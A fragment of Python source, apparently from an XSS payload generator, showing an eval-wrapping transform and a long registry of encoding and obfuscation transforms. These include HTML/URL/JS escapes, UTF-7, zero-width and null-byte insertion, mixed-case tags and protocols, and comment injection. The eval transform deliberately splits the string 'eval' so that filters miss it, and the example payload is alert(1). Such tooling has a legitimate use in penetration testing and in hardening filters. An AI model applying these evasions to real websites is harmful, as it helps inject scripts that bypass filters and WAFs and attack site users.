    context_scope = ("js_string_single", "js_string_double", "js_template_literal", "event_handler_attr", "dom_sink", "html_text")
    risk_note = "是否允许 eval / 字符串转代码取决于 CSP（unsafe-eval）、信任策略与运行时；仅作语法骨架提示。"
    example = 'ev' 'al("alert(1)")'

    def apply(self, payload: str) -> str:
        if payload.lstrip().lower().startswith("ev" + "al("):
            return payload
        escaped = payload.replace("\\", "\\\\").replace('"', '\\"')
        return "ev" + f'al("{escaped}")'


BUILTIN_ENCODING_TRANSFORMS: tuple[type[Transform], ...] = (
    HtmlDecimalTransform,
    HtmlHexTransform,
    HtmlNamedTransform,
    HtmlNoSemiTransform,
    HtmlEntityPadTransform,
    HtmlEntityUpperTransform,
    ColonEntityTransform,
    NewlineEntityTransform,
    TabEntityTransform,
    SlashEntityTransform,
    ParenEntityTransform,
    UrlSingleTransform,
    UrlDoubleTransform,
    UrlPartialTransform,
    UrlJavascriptColonTransform,
    JsUnicodeTransform,
    JsHexTransform,
    JsTemplateLiteralTransform,
    DataHtmlBase64Transform,
    DataSvgBase64Transform,
    Utf7Transform,
    Iso8859_1Transform,
    Utf16Transform,
    CssEscapeTransform,
    BackslashHexTransform,
    ZeroWidthTransform,
    ControlCharTransform,
    FullwidthTransform,
    DoubleWriteTagTransform,
    DoubleWriteProtocolTransform,
    MixedCaseProtocolTransform,
    MixedCaseTagTransform,
    MixedCaseEventTransform,
    SpaceSlashTransform,
    SpaceTabTransform,
    SpaceNewlineTransform,
    SpaceCrTransform,
    SpaceFfTransform,
    SpaceCommentTransform,
    CommentInsertTransform,
    NullByteInsertTransform,
    SemicolonEntityTransform,
    QuoteStripTransform,
    BacktickQuoteTransform,
    ParenTemplateTransform,
    BacktickCallTransform,
    EvalCommaTransform,
)
